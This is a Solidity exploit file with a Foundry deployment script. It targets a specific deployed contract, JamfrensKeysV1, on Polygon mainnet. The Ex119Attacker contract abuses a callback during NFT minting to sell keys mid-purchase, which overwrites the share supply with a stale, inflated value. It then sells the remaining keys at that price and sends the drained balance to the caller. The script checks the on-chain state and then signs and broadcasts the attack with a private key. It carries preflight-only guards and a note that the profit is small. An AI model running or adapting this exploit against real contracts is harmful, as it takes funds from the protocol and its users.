// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IJamfrensKeysV1 {
    function buyShares(uint256 creatorId, uint256 amount) external payable;
    function sellShares(uint256[] calldata tokenIds) external payable;
    function sharesSupply(uint256 creatorId) external view returns (uint256);
    function getBuyPrice(uint256 creatorId, uint256 amount) external view returns (uint256);
    function getSellPrice(uint256 creatorId, uint256 amount) external view returns (uint256);
    function jamfrensLensKey() external view returns (address);
    function protocolFeeDestination() external view returns (address);
    function userClaimable(address user) external view returns (uint256);
    function protocolSellFeePercent() external view returns (uint256);
    function creatorSellFeePercent() external view returns (uint256);
}

interface IERC721Min {
    function ownerOf(uint256 tokenId) external view returns (address);
    function balanceOf(address owner) external view returns (uint256);
}

interface IERC721Receiver {
    function onERC721Received(address operator, address from, uint256 tokenId, bytes calldata data)
        external
        returns (bytes4);
}

/// @notice Self-contained attacker for JamfrensKeysV1 v1 (0x3dbeA36CEd3cd155605b725faf7E3f66Dc5d6B2b).
/// Requires creatorId 29009 to still have sharesSupply == 1 and v1 to hold >= 7.48 POL.
contract Ex119Attacker is IERC721Receiver {
    IJamfrensKeysV1 public immutable keys;
    IERC721Min public immutable lensKey;
    uint256 public constant CREATOR = 29009; // v1 creator id with on-chain supply 1
    uint256[] public owned;
    bool public armed;
    uint256[] private toSell;

    constructor(address _keys) {
        keys = IJamfrensKeysV1(_keys);
        lensKey = IERC721Min(keys.jamfrensLensKey());
    }

    receive() external payable {}

    function onERC721Received(address, address, uint256 tokenId, bytes calldata)
        external
        override
        returns (bytes4)
    {
        owned.push(tokenId);
        if (armed) {
            armed = false;
            keys.sellShares(toSell);
        }
        return IERC721Receiver.onERC721Received.selector;
    }

    /// @notice Executes the stale-supply overwrite and returns ALL contract balance (buffer + proceeds) to caller.
    function attack() external payable {
        require(msg.value > 0, "value required");
        require(address(this).balance >= msg.value, "balance mismatch");
        require(keys.sharesSupply(CREATOR) == 1, "creator supply changed");
        // At supply 1, getBuyPrice(CREATOR, 6) == sum_{k=1..6} k^2 / 4 == 22.75 POL,
        // exactly equal to buyShares(5) + buyShares(1) with the callback sequence.
        uint256 need = keys.getBuyPrice(CREATOR, 6);
        require(msg.value >= need, "insufficient capital");
        require(need == 22.75 ether, "curve changed");

        // Step 1: buy 5 keys at supply 1 (13.75 POL), supply becomes 6.
        keys.buyShares{value: keys.getBuyPrice(CREATOR, 5)}(CREATOR, 5);
        require(owned.length == 5, "unexpected token callbacks");

        // Step 2: arm callback to sell 4 old keys during the next _safeMint.
        uint256[] memory sell4 = new uint256[](4);
        sell4[0] = owned[0];
        sell4[1] = owned[1];
        sell4[2] = owned[2];
        sell4[3] = owned[3];
        toSell = sell4;
        armed = true;
        // Outer buys 1 at supply 6 (9 POL). Callback sells 4 at supply 6 (13.50 POL gross),
        // sets supply=2, then outer overwrites final supply to 7.
        keys.buyShares{value: keys.getBuyPrice(CREATOR, 1)}(CREATOR, 1);
        require(owned.length == 6, "missing minted key");

        // Step 3: sell remaining 2 keys at stale-inflated supply 7 (15.25 POL gross).
        uint256[] memory rem = new uint256[](2);
        rem[0] = owned[4];
        rem[1] = owned[5];
        keys.sellShares(rem);
        require(lensKey.balanceOf(address(this)) == 0, "keys remain");

        uint256 payout = address(this).balance;
        (bool ok,) = msg.sender.call{value: payout}("");
        require(ok, "sweep failed");
    }
}

/// @notice Guarded Foundry script. Default invocation without --broadcast is simulation only.
/// EX119_PREFLIGHT_ONLY=1 performs read-only checks and exits without reading any key.
contract Ex119Jamfrens is Script {
    address constant V1 = 0x3dbeA36CEd3cd155605b725faf7E3f66Dc5d6B2b;
    uint256 constant CREATOR = 29009;
    uint256 constant DEFAULT_CAPITAL = 23 ether;

    function run() external {
        bool preflightOnly = vm.envOr("EX119_PREFLIGHT_ONLY", uint256(0)) == 1;
        uint256 capital = vm.envOr("EX119_CAPITAL_WEI", DEFAULT_CAPITAL);
        require(block.chainid == 137, "wrong chain id (expected Polygon 137)");
        require(capital >= 22.75 ether && capital <= 30 ether, "capital outside guarded range");

        IJamfrensKeysV1 keys = IJamfrensKeysV1(V1);
        require(V1.code.length > 0, "v1 has no code");
        require(keys.protocolSellFeePercent() == 1e16, "protocol sell fee changed");
        require(keys.creatorSellFeePercent() == 1e16, "creator sell fee changed");
        require(keys.sharesSupply(CREATOR) == 1, "creator 29009 supply != 1");
        require(keys.getBuyPrice(CREATOR, 5) == 13.75 ether, "buy5 price changed");
        require(keys.getBuyPrice(CREATOR, 1) == 0.25 ether, "buy1 price changed");
        address owner = IERC721Min(keys.jamfrensLensKey()).ownerOf(CREATOR);
        require(owner != address(0), "creator has no Lens owner");
        uint256 v1Bal = V1.balance;
        require(v1Bal >= 7.48 ether, "v1 balance below 7.48 POL");
        console2.log("block.chainid", block.chainid);
        console2.log("block.number", block.number);
        console2.log("v1 balance wei", v1Bal);
        console2.log("creator 29009 supply", keys.sharesSupply(CREATOR));
        console2.log("expected net pre-gas wei", uint256(5.425 ether));
        console2.log("NO-GO note: net USD is well below $5; see ../REPORT.md");

        if (preflightOnly) {
            console2.log("EX119 preflight-only OK (no signing, no broadcast)");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        // Re-check immediately before broadcast.
        require(keys.sharesSupply(CREATOR) == 1, "supply changed before broadcast");
        require(V1.balance >= 7.48 ether, "v1 balance changed before broadcast");
        vm.startBroadcast(pk);
        Ex119Attacker atk = new Ex119Attacker(V1);
        atk.attack{value: capital}();
        vm.stopBroadcast();
        console2.log("attacker deployed", address(atk));
    }
}
